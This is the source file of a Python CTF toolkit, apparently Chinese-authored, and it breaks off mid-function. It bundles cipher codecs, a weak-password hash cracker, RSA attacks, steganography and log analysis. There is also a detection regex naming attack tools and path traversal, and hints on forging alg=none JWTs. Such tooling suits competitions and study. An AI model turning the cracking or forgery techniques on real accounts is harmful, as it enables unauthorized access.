#!/usr/bin/env python3
"""火柴 CTF 全能工具 — CLI + GUI 双模式，纯本地运行，零第三方依赖（图片 LSB 需 Pillow，可选）。

CLI:
  python ctf.py codec b64 -d ZmxhZ3t0ZXN0fQ==
  python ctf.py codec caesar --brute "Khoor"
  python ctf.py hash id 5d41402abc4b2a76b9719d911017c592
  python ctf.py hash calc hello
  python ctf.py hash crack 5d41402abc4b2a76b9719d911017c592 [-w dict.txt]
  python ctf.py rsa --p 61 --q 53 --e 17 --m 65
  python ctf.py rsa --factor 3233
  python ctf.py log access.log
  python ctf.py stego lsb image.png
  python ctf.py stego strings image.png
  python ctf.py payload [关键词]
  python ctf.py ports [关键词]
  python ctf.py cmd [关键词]
  python ctf.py gui
无参数启动 GUI。
"""
__version__ = "1.1.0"
import argparse
import base64
import binascii
import datetime
import hashlib
import html as html_mod
import ipaddress
import json
import math
import os
import random
import re
import struct
import sys
import time
import urllib.parse
import zipfile
import zlib
from collections import Counter

# ---------------------------------------------------------------- 编解码
MORSE = {
    "A": ".-", "B": "-...", "C": "-.-.", "D": "-..", "E": ".", "F": "..-.",
    "G": "--.", "H": "....", "I": "..", "J": ".---", "K": "-.-", "L": ".-..",
    "M": "--", "N": "-.", "O": "---", "P": ".--.", "Q": "--.-", "R": ".-.",
    "S": "...", "T": "-", "U": "..-", "V": "...-", "W": ".--", "X": "-..-",
    "Y": "-.--", "Z": "--..", "0": "-----", "1": ".----", "2": "..---",
    "3": "...--", "4": "....-", "5": ".....", "6": "-....", "7": "--...",
    "8": "---..", "9": "----.", ".": ".-.-.-", ",": "--..--", "?": "..--..",
    "'": ".----.", "!": "-.-.--", "/": "-..-.", "(": "-.--.", ")": "-.--.-",
    "&": ".-...", ":": "---...", ";": "-.-.-.", "=": "-...-", "+": ".-.-.",
    "-": "-....-", "_": "..--.-", '"': ".-..-.", "$": "...-..-", "@": ".--.-.",
}
RMORSE = {v: k for k, v in MORSE.items()}


def caesar(s, n):
    out = []
    for c in s:
        if c.isalpha() and c.isascii():
            base = 65 if c.isupper() else 97
            out.append(chr((ord(c) - base + n) % 26 + base))
        else:
            out.append(c)
    return "".join(out)


def rail_enc(s, r):
    if r < 2:
        return s
    rows = [""] * r
    row, step = 0, 1
    for c in s:
        rows[row] += c
        if row == 0:
            step = 1
        elif row == r - 1:
            step = -1
        row += step
    return "".join(rows)


def rail_dec(s, r):
    if r < 2:
        return s
    pos, row, step = [], 0, 1
    for _ in s:
        pos.append(row)
        if row == 0:
            step = 1
        elif row == r - 1:
            step = -1
        row += step
    counts = Counter(pos)
    rows, off = [], 0
    for i in range(r):
        rows.append(s[off:off + counts[i]])
        off += counts[i]
    idx = [0] * r
    out = []
    for p in pos:
        out.append(rows[p][idx[p]])
        idx[p] += 1
    return "".join(out)


def vigenere(s, key, direction=1):
    if not key:
        raise ValueError("维吉尼亚需要密钥 -k")
    out, j = [], 0
    for c in s:
        if c.isalpha() and c.isascii():
            base = 65 if c.isupper() else 97
            k = ord(key[j % len(key)].lower()) - 97
            out.append(chr((ord(c) - base + direction * k) % 26 + base))
            j += 1
        else:
            out.append(c)
    return "".join(out)


# ---- v1.1 编解码扩展 ----
B58="123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
B62="0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
def _base_n_enc(data, alphabet):
    if not data: return ""
    n=int.from_bytes(data,"big"); out=""
    while n: n,r=divmod(n,len(alphabet)); out=alphabet[r]+out
    pad=len(data)-len(data.lstrip(b"\x00"))
    return alphabet[0]*pad+(out or "")
def _base_n_dec(text, alphabet):
    text=text.strip()
    if not text: return b""
    n=0
    for c in text:
        if c not in alphabet: raise ValueError(f"非法字符 {c}")
        n=n*len(alphabet)+alphabet.index(c)
    pad=len(text)-len(text.lstrip(alphabet[0]))
    body=n.to_bytes((n.bit_length()+7)//8,"big") if n else b""
    return b"\x00"*pad+body
BACON={c:format(i,"05b").replace("0","A").replace("1","B") for i,c in enumerate("ABCDEFGHIJKLMNOPQRSTUVWXYZ")}
RBACON={v:k for k,v in BACON.items()}
def bacon_codec(text,decode=False):
    if decode:
        t=re.sub(r"[^ABab01]","",text).upper().replace("0","A").replace("1","B")
        return "".join(RBACON.get(t[i:i+5],"?") for i in range(0,len(t)-4,5))
    return " ".join(BACON[c] for c in text.upper() if c in BACON)
def _playfair_square(key):
    seen=[]
    for c in (key.upper().replace("J","I")+"ABCDEFGHIKLMNOPQRSTUVWXYZ"):
        if c.isalpha() and c not in seen: seen.append(c)
    return seen
def playfair_codec(text,key,decode=False):
    if not key: raise ValueError("Playfair 需要密钥 -k")
    sq=_playfair_square(key); pos={c:(i//5,i%5) for i,c in enumerate(sq)}
    t=[c for c in text.upper().replace("J","I") if c.isalpha()]
    if not decode:
        pairs=[]; i=0
        while i<len(t):
            a=t[i]; b=t[i+1] if i+1<len(t) else "X"
            if a==b: b="X"; i+=1
            else: i+=2
            pairs.append((a,b))
    else:
        pairs=[(t[i],t[i+1]) for i in range(0,len(t)-1,2)]
    out=[]
    shift=-1 if decode else 1
    for a,b in pairs:
        ra,ca=pos[a]; rb,cb=pos[b]
        if ra==rb: out+=sq[ra*5+(ca+shift)%5]+sq[rb*5+(cb+shift)%5]
        elif ca==cb: out+=sq[((ra+shift)%5)*5+ca]+sq[((rb+shift)%5)*5+cb]
        else: out+=sq[ra*5+cb]+sq[rb*5+ca]
    return "".join(out)
def affine_codec(text,key,decode=False):
    try: a,b=map(int,key.split(","))
    except Exception: raise ValueError("仿射密钥格式 -k a,b（a 与 26 互质）")
    if math.gcd(a,26)!=1: raise ValueError("a 必须与 26 互质")
    inv=pow(a,-1,26); out=[]
    for c in text:
        if c.isalpha() and c.isascii():
            base=65 if c.isupper() else 97; x=ord(c)-base
            y=inv*(x-b)%26 if decode else (a*x+b)%26
            out.append(chr(y+base))
        else: out.append(c)
    return "".join(out)
def hill_codec(text,key,decode=False):
    try: m=list(map(int,key.split(","))); assert len(m)==4
    except Exception: raise ValueError("希尔密钥格式 -k a,b,c,d（2x2）")
    a,b,c,d=m; det=(a*d-b*c)%26
    if math.gcd(det,26)!=1: raise ValueError("希尔矩阵行列式须与 26 互质")
    if decode:
        inv=pow(det,-1,26); a,b,c,d=(d*inv)%26,(-b*inv)%26,(-c*inv)%26,(a*inv)%26
    t=[ord(x)-65 for x in text.upper() if x.isalpha()]
    if len(t)%2: t.append(23)
    out=[]
    for i in range(0,len(t),2):
        out.append(chr((a*t[i]+b*t[i+1])%26+65)); out.append(chr((c*t[i]+d*t[i+1])%26+65))
    return "".join(out)
ZW0,ZW1="\u200b","\u200c"
def zerowidth_codec(text,decode=False):
    if decode:
        bits="".join("0" if c==ZW0 else "1" for c in text if c in (ZW0,ZW1))
        return bytes(int(bits[i:i+8],2) for i in range(0,len(bits)-7,8)).decode("utf-8","replace")
    return "".join(ZW1 if bit=="1" else ZW0 for byte in text.encode() for bit in format(byte,"08b"))
def dna_codec(text,decode=False):
    mp={"00":"A","01":"C","10":"G","11":"T"}; rev={v:k for k,v in mp.items()}
    if decode:
        bits="".join(rev[c] for c in text.upper() if c in rev)
        return bytes(int(bits[i:i+8],2) for i in range(0,len(bits)-7,8)).decode("utf-8","replace")
    return "".join(mp[format(b,"08b")[i:i+2]] for b in text.encode() for i in range(0,8,2))
def quoted_codec(text,decode=False):
    import quopri
    return quopri.decodestring(text.encode()).decode("utf-8","replace") if decode else quopri.encodestring(text.encode()).decode()
def puny_codec(text,decode=False):
    return text.encode().decode("punycode") if decode else text.encode("punycode").decode()
CODEC_KINDS=["b64","b32","b85","b58","b62","hex","url","unicode","html","morse","caesar","rail","vigenere","rot13","bin","oct","dec","atbash","xor","bf","rev","bacon","playfair","affine","hill","zerowidth","dna","qp","puny"]


def codec(kind, text, decode=False, key=""):
    if kind == "b64":
        return (base64.b64decode(re.sub(r"\s", "", text)).decode("utf-8", "replace")
                if decode else base64.b64encode(text.encode()).decode())
    if kind == "hex":
        return (bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", text)).decode("utf-8", "replace")
                if decode else text.encode().hex())
    if kind == "url":
        return urllib.parse.unquote(text) if decode else urllib.parse.quote(text)
    if kind == "unicode":
        if decode:
            return re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), text)
        return "".join(f"\\u{ord(c):04x}" for c in text)
    if kind == "morse":
        if decode:
            return "".join(" " if w == "/" else RMORSE.get(w, "?") for w in text.split())
        return " ".join(MORSE.get(c, "/" if c == " " else "") for c in text.upper())
    if kind == "caesar":
        n = int(key) if key else 3
        return caesar(text, -n if decode else n)
    if kind == "rail":
        r = int(key) if key else 3
        return rail_dec(text, r) if decode else rail_enc(text, r)
    if kind == "vigenere":
        return vigenere(text, key, -1 if decode else 1)
    if kind == "rot13":
        return caesar(text, 13)
    if kind == "bin":
        if decode:
            return bytes(int(b, 2) for b in text.split()).decode("utf-8", "replace")
        return " ".join(f"{b:08b}" for b in text.encode())
    if kind == "rev":
        return text[::-1]
    if kind == "b32":
        return (base64.b32decode(re.sub(r"\s", "", text).upper()).decode("utf-8", "replace")
                if decode else base64.b32encode(text.encode()).decode())
    if kind == "b85":
        return (base64.b85decode(text.strip()).decode("utf-8", "replace")
                if decode else base64.b85encode(text.encode()).decode())
    if kind == "html":
        return html_mod.unescape(text) if decode else html_mod.escape(text)
    if kind == "oct":
        if decode:
            return bytes(int(x, 8) for x in re.findall(r"[0-7]+", text)).decode("utf-8", "replace")
        return " ".join(f"{b:o}" for b in text.encode())
    if kind == "dec":
        if decode:
            return bytes(int(x) for x in re.findall(r"\d+", text)).decode("utf-8", "replace")
        return " ".join(str(b) for b in text.encode())
    if kind == "atbash":
        return "".join(chr(219 - ord(c)) if c.islower() and c.isascii()
                       else chr(155 - ord(c)) if c.isupper() and c.isascii() else c
                       for c in text)
    if kind == "xor":
        if not key:
            raise ValueError("xor 需要密钥 -k（字符串或 0xNN 单字节）")
        kb = bytes([int(key, 16)]) if re.fullmatch(r"0x[0-9a-fA-F]{1,2}", key) else key.encode()
        if decode:
            raw = bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", text))
            return bytes(b ^ kb[i % len(kb)] for i, b in enumerate(raw)).decode("utf-8", "replace")
        return bytes(b ^ kb[i % len(kb)] for i, b in enumerate(text.encode())).hex()
    if kind == "bf":
        return brainfuck_run(text) if decode else brainfuck_encode(text)
    if kind == "b58":
        return _base_n_dec(text,B58).decode("utf-8","replace") if decode else _base_n_enc(text.encode(),B58)
    if kind == "b62":
        return _base_n_dec(text,B62).decode("utf-8","replace") if decode else _base_n_enc(text.encode(),B62)
    if kind == "bacon": return bacon_codec(text,decode)
    if kind == "playfair": return playfair_codec(text,key,decode)
    if kind == "affine": return affine_codec(text,key,decode)
    if kind == "hill": return hill_codec(text,key,decode)
    if kind == "zerowidth": return zerowidth_codec(text,decode)
    if kind == "dna": return dna_codec(text,decode)
    if kind == "qp": return quoted_codec(text,decode)
    if kind == "puny": return puny_codec(text,decode)
    raise ValueError(f"未知编码类型: {kind}")


def brainfuck_encode(text):
    out, cur = [], 0
    for b in text.encode():
        diff = (b - cur) % 256
        out.append("+" * diff if diff <= 128 else "-" * (256 - diff))
        out.append(".")
        cur = b
    return "".join(out)


def brainfuck_run(code, max_steps=1_000_000):
    tape = bytearray(30000)
    ptr = pc = steps = 0
    out = bytearray()
    jump, stack = {}, []
    for i, ch in enumerate(code):
        if ch == "[":
            stack.append(i)
        elif ch == "]":
            if not stack:
                raise ValueError("Brainfuck 括号不匹配")
            j = stack.pop(); jump[i] = j; jump[j] = i
    if stack:
        raise ValueError("Brainfuck 括号不匹配")
    while pc < len(code):
        steps += 1
        if steps > max_steps:
            raise ValueError("Brainfuck 步数超限")
        ch = code[pc]
        if ch == ">": ptr = (ptr + 1) % len(tape)
        elif ch == "<": ptr = (ptr - 1) % len(tape)
        elif ch == "+": tape[ptr] = (tape[ptr] + 1) % 256
        elif ch == "-": tape[ptr] = (tape[ptr] - 1) % 256
        elif ch == ".": out.append(tape[ptr])
        elif ch == ",": tape[ptr] = 0
        elif ch == "[" and tape[ptr] == 0: pc = jump[pc]
        elif ch == "]" and tape[ptr] != 0: pc = jump[pc]
        pc += 1
    return out.decode("utf-8", "replace")


# ---------------------------------------------------------------- 哈希
WEAK = ("123456 password 123456789 12345 12345678 qwerty 1234567 111111 "
        "1234567890 123123 abc123 1234 password1 iloveyou 1q2w3e4r 000000 "
        "qwerty123 zaq12wsx dragon sunshine princess letmein 654321 monkey "
        "1qaz2wsx 123321 qwertyuiop superman asdfghjkl admin root toor "
        "passw0rd P@ssw0rd flag ctf huocai 888888 666666 a123456 123qwe "
        "qwe123 test guest user changeme secret hello world").split()



def _md4(data):
    def lrot(x,n): return ((x<<n)|(x>>(32-n)))&0xffffffff
    msg=bytearray(data); bitlen=len(data)*8
    msg.append(0x80)
    while len(msg)%64!=56: msg.append(0)
    msg+=struct.pack("<Q",bitlen)
    A,B,C,D=0x67452301,0xefcdab89,0x98badcfe,0x10325476
    F=lambda x,y,z:(x&y)|(~x&z); G=lambda x,y,z:(x&y)|(x&z)|(y&z); H=lambda x,y,z:x^y^z
    for off in range(0,len(msg),64):
        X=list(struct.unpack("<16I",msg[off:off+64])); a,b,c,d=A,B,C,D
        for i in range(16):
            k=i; sh=[3,7,11,19][i%4]
            if i%4==0: a=lrot((a+F(b,c,d)+X[k])&0xffffffff,sh)
            elif i%4==1: d=lrot((d+F(a,b,c)+X[k])&0xffffffff,sh)
            elif i%4==2: c=lrot((c+F(d,a,b)+X[k])&0xffffffff,sh)
            else: b=lrot((b+F(c,d,a)+X[k])&0xffffffff,sh)
        for i in range(16):
            k=(i%4)*4+i//4; sh=[3,5,9,13][i%4]
            if i%4==0: a=lrot((a+G(b,c,d)+X[k]+0x5a827999)&0xffffffff,sh)
            elif i%4==1: d=lrot((d+G(a,b,c)+X[k]+0x5a827999)&0xffffffff,sh)
            elif i%4==2: c=lrot((c+G(d,a,b)+X[k]+0x5a827999)&0xffffffff,sh)
            else: b=lrot((b+G(c,d,a)+X[k]+0x5a827999)&0xffffffff,sh)
        for i in range(16):
            k=[0,8,4,12,2,10,6,14,1,9,5,13,3,11,7,15][i]; sh=[3,9,11,15][i%4]
            if i%4==0: a=lrot((a+H(b,c,d)+X[k]+0x6ed9eba1)&0xffffffff,sh)
            elif i%4==1: d=lrot((d+H(a,b,c)+X[k]+0x6ed9eba1)&0xffffffff,sh)
            elif i%4==2: c=lrot((c+H(d,a,b)+X[k]+0x6ed9eba1)&0xffffffff,sh)
            else: b=lrot((b+H(c,d,a)+X[k]+0x6ed9eba1)&0xffffffff,sh)
        A=(A+a)&0xffffffff; B=(B+b)&0xffffffff; C=(C+c)&0xffffffff; D=(D+d)&0xffffffff
    return struct.pack("<4I",A,B,C,D)
def ntlm_hash(s): return _md4(s.encode("utf-16-le")).hex()
def mysql_hash(s): return "*"+hashlib.sha1(hashlib.sha1(s.encode()).digest()).hexdigest().upper()
def crc64(data):
    poly=0xC96C5795D7870F42; crc=0xFFFFFFFFFFFFFFFF
    for b in data:
        crc^=b
        for _ in range(8): crc=(crc>>1)^(poly if crc&1 else 0)
    return crc^0xFFFFFFFFFFFFFFFF

def hash_identify(s):
    s = s.strip()
    out = []
    if re.fullmatch(r"[0-9a-fA-F]+", s):
        m = {32: "MD5 / NTLM / MD4", 40: "SHA-1 / MySQL41(带*)", 56: "SHA-224 / SHA3-224", 64: "SHA-256 / SHA3-256 / BLAKE2s",
             96: "SHA-384 / SHA3-384", 128: "SHA-512 / SHA3-512 / BLAKE2b"}
        out.append(f"长度 {len(s)} hex → {m.get(len(s), '未知长度')}")
    if re.match(r"\$2[aby]\$", s):
        out.append("bcrypt")
    if s.startswith("$1$"):
        out.append("md5crypt")
    if s.startswith("$5$"):
        out.append("sha256crypt")
    if s.startswith("$6$"):
        out.append("sha512crypt")
    if s.startswith("$argon2"):
        out.append("Argon2")
    if re.fullmatch(r"\*[0-9a-fA-F]{40}", s): out.append("MySQL 4.1+ (*SHA1(SHA1))")
    if re.fullmatch(r"[0-9a-fA-F]{16}", s): out.append("MySQL323 / CRC64 / 半 MD5")
    if s.startswith("$7$"): out.append("scrypt")
    if s.startswith("$y$"): out.append("yescrypt")
    if re.fullmatch(r"[0-9a-fA-F]{32}:[0-9a-fA-F]+", s):
        out.append("MD5 加盐 (hash:salt)")
    return "\n".join(out) if out else "未识别：可能不是哈希，或为自定义格式"


def hash_calc(s):
    b = s.encode()
    lines=[f"{name:<10} {hashlib.new(name, b).hexdigest()}" for name in
           ("md5","sha1","sha224","sha256","sha384","sha512","sha3_224","sha3_256","sha3_384","sha3_512","blake2s","blake2b")]
    lines += [f"{'md4':<10} {_md4(b).hex()}", f"{'ntlm':<10} {ntlm_hash(s)}",
              f"{'mysql':<10} {mysql_hash(s)}", f"{'crc32':<10} {zlib.crc32(b)&0xffffffff:08x}",
              f"{'crc64':<10} {crc64(b):016x}"]
    return "\n".join(lines)


def hash_crack(target, words=None):
    target = target.strip().lower()
    for w in (words if words is not None else WEAK):
        b = w.encode()
        cands={hashlib.new(n,b).hexdigest() for n in ("md5","sha1","sha224","sha256","sha384","sha512","sha3_256","sha3_512","blake2s")}
        cands |= {_md4(b).hex(), ntlm_hash(w), mysql_hash(w).lower(), mysql_hash(w)[1:].lower(),
                  f"{zlib.crc32(b)&0xffffffff:08x}", f"{crc64(b):016x}"}
        if target.lstrip("*") in {c.lstrip("*") for c in cands}:
            return w
    return None


# ---------------------------------------------------------------- RSA
def rsa_compute(p=None, q=None, e=65537, n=None, m=None, c=None):
    lines = []
    d = None
    if p and q:
        n = p * q
        phi = (p - 1) * (q - 1)
        d = pow(e, -1, phi)
        lines += [f"n = {n}", f"φ(n) = {phi}", f"e = {e}", f"d = {d}"]
    if m is not None and n:
        lines.append(f"c = m^e mod n = {pow(m, e, n)}")
    if c is not None and n and d:
        mm = pow(c, d, n)
        lines.append(f"m = c^d mod n = {mm}")
        try:
            h = format(mm, "x")
            if len(h) % 2:
                h = "0" + h
            lines.append(f"文本 = {bytes.fromhex(h).decode()}")
        except Exception:
            pass
    return "\n".join(lines) if lines else "需要 p、q（算 d）或 n+m（加密）"


def rsa_factor(n, limit=10_000_000):
    if n % 2 == 0:
        return 2, n // 2
    i = 3
    while i * i <= n and i < limit:
        if n % i == 0:
            return i, n // i
        i += 2
    return None


# ---------------------------------------------------------------- 日志
def log_analyze(text):
    lines = [l for l in text.splitlines() if l.strip()]
    ips = Counter(re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", text)).most_common(10)
    codes = Counter(re.findall(r'"\s(\d{3})\s', text))
    paths = Counter(p.split("?")[0] for p in
                    re.findall(r'"(?:GET|POST|PUT|DELETE|HEAD|OPTIONS)\s+([^"\s]+)', text)).most_common(10)
    sus = [l for l in lines if re.search(
        r"union\s+select|or\s+1=1|<script|etc/passwd|\.\./|sqlmap|nmap|nikto|hydra|gobuster|ffuf|dirbuster",
        l, re.I)]
    flags = re.findall(r"flag\{[^}]*\}|CTF\{[^}]*\}", text, re.I)
    fmt = lambda pairs: "\n".join(f"  {k}  ×{v}" for k, v in pairs) or "  无"
    return (f"总行数 {len(lines)}\n\nTop IP:\n{fmt(ips)}\n\n"
            f"状态码: {'  '.join(f'{k}×{v}' for k, v in codes.items()) or '无'}\n\n"
            f"Top 路径:\n{fmt(paths)}\n\n可疑请求 {len(sus)} 条:\n"
            + ("\n".join(sus[:15]) or "  无")
            + f"\n\nFlag: {' '.join(flags) or '未发现'}")


# ---------------------------------------------------------------- 隐写
def img_strings(path, min_len=5):
    data = open(path, "rb").read()
    out = [m.decode() for m in re.findall(rb"[\x20-\x7e]{%d,}" % min_len, data)]
    flags = re.findall(r"flag\{[^}]*\}|CTF\{[^}]*\}", " ".join(out), re.I)
    return (f"文件 {len(data)} 字节，字符串 {len(out)} 条\n"
            f"Flag: {' '.join(flags) or '未发现'}\n" + "\n".join(out[:80]))


def lsb_extract(path):
    try:
        from PIL import Image
    except ImportError:
        return "需要 Pillow：pip install Pillow"
    img = Image.open(path).convert("RGB")
    bits = []
    for px in img.getdata():
        for ch in px:
            bits.append(ch & 1)
    byts = bytearray()
    for i in range(0, len(bits) - 7, 8):
        b = 0
        for bit in bits[i:i + 8]:
            b = (b << 1) | bit
        byts.append(b)
        if len(byts) > 200_000:
            break
    txt = bytes(byts).decode("utf-8", "replace")
    flag = re.search(r"flag\{[^}]*\}|CTF\{[^}]*\}", txt, re.I)
    printable = re.sub(r"[^\x20-\x7e\n]", "·", txt)[:2000]
    return (f"尺寸 {img.width}×{img.height}\nFlag: {flag.group(0) if flag else '未直接发现'}\n"
            f"LSB 文本预览:\n{printable}")


# ---------------------------------------------------------------- 智能识别 / 文本分析
FLAG_RE = re.compile(r"(?:flag|ctf|DASCTF|HCTF|NSSCTF|ISCC|GXYCTF)\{[^}\s]{1,200}\}", re.I)


def flag_scan(data):
    text = data.decode("utf-8", "ignore") if isinstance(data, (bytes, bytearray)) else str(data)
    # 同时扫 UTF-16LE 文本（Windows 内存/注册表常见）
    if isinstance(data, (bytes, bytearray)):
        text += "\n" + bytes(data).decode("utf-16-le", "ignore")
    found = sorted(set(FLAG_RE.findall(text)))
    return "\n".join(found) if found else "未发现 flag 格式字符串"


def _printable_ratio(s):
    return sum(c.isprintable() or c in "\n\t" for c in s) / max(len(s), 1)


def auto_decode(text, max_depth=6):
    """多层编码自动剥：BFS 尝试常见编码，输出最优链。"""
    start = text.strip()
    seen = {start}
    frontier = [(start, [])]
    results = []
    kinds = ["b64", "b32", "b85", "hex", "url", "unicode", "html", "bin", "oct", "dec", "morse", "rot13", "rev", "atbash"]
    for depth in range(max_depth):
        nxt = []
        for cur, chain in frontier:
            if FLAG_RE.search(cur):
                results.append((100 + depth, chain, cur))
            for kind in kinds:
                try:
                    if kind == "hex" and not re.fullmatch(r"[0-9a-fA-F\s]{4,}", cur):
                        continue
                    if kind == "b64" and not re.fullmatch(r"[A-Za-z0-9+/=\s]{4,}", cur):
                        continue
                    if kind == "bin" and not re.fullmatch(r"[01\s]{8,}", cur):
                        continue
                    if kind == "morse" and not re.fullmatch(r"[.\-/ ]{3,}", cur):
                        continue
                    dec = codec(kind, cur, decode=True)
                except Exception:
                    continue
                if not dec or dec == cur or dec in seen or len(dec) > 100_000:
                    continue
                if _printable_ratio(dec) < 0.85:
                    continue
                seen.add(dec)
                entry = (dec, chain + [kind])
                nxt.append(entry)
                score = _printable_ratio(dec) * 10 - depth
                if FLAG_RE.search(dec):
                    score += 100
                if re.search(r"\b(the|flag|key|password|hello)\b", dec, re.I):
                    score += 5
                results.append((score, entry[1], dec))
        frontier = nxt[:60]
        if not frontier:
            break
    if not results:
        return "未能自动识别（可手动试 codec 各类型 / 凯撒爆破 / 异或）"
    results.sort(key=lambda x: -x[0])
    lines = []
    for score, chain, dec in results[:8]:
        lines.append(f"[{' → '.join(chain) or '原文'}] {dec[:300]}")
    return "\n".join(lines)


def freq_analyze(text):
    letters = [c.lower() for c in text if c.isalpha() and c.isascii()]
    if not letters:
        return "无英文字母"
    cnt = Counter(letters)
    total = len(letters)
    ic = sum(v * (v - 1) for v in cnt.values()) / (total * (total - 1)) if total > 1 else 0
    lines = [f"字母 {total} 个，重合指数 IC={ic:.4f}（英文≈0.066，随机≈0.038）"]
    for c, v in cnt.most_common():
        lines.append(f"  {c} {v:>5} {v/total*100:5.1f}% {'#' * int(v/total*100)}")
    lines.append("英文频率序: etaoinshrdlcumwfgypbvkjxqz")
    return "\n".join(lines)


def ioc_extract(text):
    groups = {
        "URL": re.findall(r"https?://[^\s\"'<>]+", text),
        "邮箱": re.findall(r"[\w.+-]+@[\w-]+\.[\w.-]+", text),
        "IPv4": re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", text),
        "域名": re.findall(r"\b(?:[a-zA-Z0-9-]+\.)+(?:com|cn|net|org|io|top|xyz|info|edu|gov)\b", text),
        "MD5": re.findall(r"\b[0-9a-fA-F]{32}\b", text),
        "SHA256": re.findall(r"\b[0-9a-fA-F]{64}\b", text),
        "Flag": FLAG_RE.findall(text),
        "手机号": re.findall(r"\b1[3-9]\d{9}\b", text),
    }
    lines = []
    for name, vals in groups.items():
        uniq = sorted(set(vals))
        if uniq:
            lines.append(f"{name} ({len(uniq)}):")
            lines += [f"  {v}" for v in uniq[:50]]
    return "\n".join(lines) or "未提取到 IOC"


def radix_convert(value, from_base=10):
    n = int(str(value).strip(), from_base)
    return (f"十进制 {n}\n十六进制 {hex(n)}\n八进制 {oct(n)}\n二进制 {bin(n)}\n"
            f"字节长度 {(n.bit_length()+7)//8}，bytes={n.to_bytes((n.bit_length()+7)//8 or 1, 'big').hex()}")


def timestamp_convert(value):
    v = float(value)
    if v > 1e12:  # 毫秒
        v /= 1000
    dt_utc = datetime.datetime.fromtimestamp(v, datetime.timezone.utc)
    dt_local = datetime.datetime.fromtimestamp(v).astimezone()
    return (f"Unix 秒 {int(v)}\nUTC {dt_utc:%Y-%m-%d %H:%M:%S}\n"
            f"本地 {dt_local:%Y-%m-%d %H:%M:%S %Z}\n当前时间戳 {int(time.time())}")


def ip_calc(cidr):
    net = ipaddress.ip_network(cidr.strip(), strict=False)
    hosts = list(net.hosts()) if net.num_addresses <= 65536 else []
    lines = [f"网络 {net.network_address}/{net.prefixlen}", f"掩码 {net.netmask}",
             f"广播 {net.broadcast_address}", f"地址总数 {net.num_addresses}",
             f"可用主机 {max(net.num_addresses - 2, 0) if net.version == 4 else net.num_addresses}"]
    if hosts:
        lines.append(f"主机范围 {hosts[0]} ~ {hosts[-1]}")
    addr = ipaddress.ip_address(cidr.split("/")[0])
    lines.append(f"IP 整数 {int(addr)}，十六进制 {hex(int(addr))}")
    lines.append(f"私有地址: {addr.is_private}，回环: {addr.is_loopback}")
    return "\n".join(lines)


def crt_solve(pairs):
    """pairs: [(余数, 模数), ...]，模数两两互质。"""
    x, M = 0, 1
    for r, m in pairs:
        inv = pow(M, -1, m)
        x = x + M * ((r - x) * inv % m)
        M *= m
        x %= M
    return x, M


def jwt_parse(token):
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise ValueError("JWT 应为 header.payload.signature 三段")
    def dec(seg):
        seg += "=" * (-len(seg) % 4)
        return json.loads(base64.urlsafe_b64decode(seg))
    header, payload = dec(parts[0]), dec(parts[1])
    lines = [f"Header: {json.dumps(header, ensure_ascii=False)}",
             f"Payload: {json.dumps(payload, ensure_ascii=False)}"]
    for k in ("exp", "iat", "nbf"):
        if k in payload:
            lines.append(f"{k} = {payload[k]} → {datetime.datetime.fromtimestamp(payload[k], datetime.timezone.utc):%Y-%m-%d %H:%M:%S} UTC")
    if str(header.get("alg", "")).lower() == "none":
        lines.append("⚠ alg=none：无签名，服务端若接受即可伪造任意身份")
    if header.get("alg", "").startswith("HS"):
        lines.append("提示: HS256 弱密钥可用 hashcat -m 16500 爆破")
    if "kid" in header:
        lines.append("提示: 含 kid 字段，CTF 常考 kid 路径穿越/SQL 注入")
    return "\n".join(lines)


def cookie_analyze(header):
    parts = [p.strip() for p in header.split(";") if p.strip()]
    lines = []
    for p in parts:
        low = p.lower()
        if low.startswith("httponly"):
            lines.append("HttpOnly ✓（JS 读不到，XSS 难偷）")
        elif low.startswith("secure"):
            lines.append("Secure ✓（仅 HTTPS）")
        elif low.startswith("samesite"):
            lines.append(f"SameSite: {p.split('=',1)[-1]}（CSRF 防护）")
        elif "=" in p:
            k, v = p.split("=", 1)
            hint = ""
            if re.fullmatch(r"[0-9a-fA-F]{32}", v.strip()):
                hint = " ← 疑似 MD5"
            elif v.count(".") == 2 and len(v) > 40:
                hint = " ← 疑似 JWT，用 jwt 命令解析"
            elif re.fullmatch(r"[A-Za-z0-9+/=]{8,}", v.strip()):
                hint = " ← 疑似 Base64"
            lines.append(f"{k} = {v}{hint}")
        else:
            lines.append(p)
    if not any("httponly" in p.lower() for p in parts):
        lines.append("⚠ 无 HttpOnly")
    if not any("secure" in p.lower() for p in parts):
        lines.append("⚠ 无 Secure")
    return "\n".join(lines)


# ---------------------------------------------------------------- RSA 进阶
def _convergents(num, den):
    a = []
    while den:
        a.append(num // den)
        num, den = den, num % den
    p0, p1, q0, q1 = 0, 1, 1, 0
    for ai in a:
        p0, p1 = p1, ai * p1 + p0
        q0, q1 = q1, ai * q1 + q0
        yield p1, q1


def rsa_wiener(e, n, c=None):
    """Wiener 攻击：d 过小。返回 (d, m|None) 或 None。"""
    for k, d in _convergents(e, n):
        if k == 0 or (e * d - 1) % k:
            continue
        phi = (e * d - 1) // k
        s = n - phi + 1
        disc = s * s - 4 * n
        if disc < 0:
            continue
        t = math.isqrt(disc)
        if t * t == disc and (s + t) % 2 == 0:
            return d, (pow(c, d, n) if c is not None else None)
    return None


def rsa_common_modulus(n, e1, c1, e2, c2):
    g, s, t = _egcd(e1, e2)
    if g != 1:
        raise ValueError("e1、e2 不互质，共模攻击不适用")
    def term(c, x):
        return pow(c, x, n) if x >= 0 else pow(pow(c, -1, n), -x, n)
    return term(c1, s) * term(c2, t) % n


def _egcd(a, b):
    if b == 0:
        return a, 1, 0
    g, x, y = _egcd(b, a % b)
    return g, y, x - (a // b) * y


def int_nth_root(x, n):
    if x < 0:
        raise ValueError("负数")
    lo, hi = 0, 1 << ((x.bit_length() + n - 1) // n + 1)
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if pow(mid, n) <= x:
            lo = mid
        else:
            hi = mid - 1
    return lo


def rsa_small_e(e, c):
    m = int_nth_root(c, e)
    return m if pow(m, e) == c else None


def rsa_hastad(pairs, e=3):
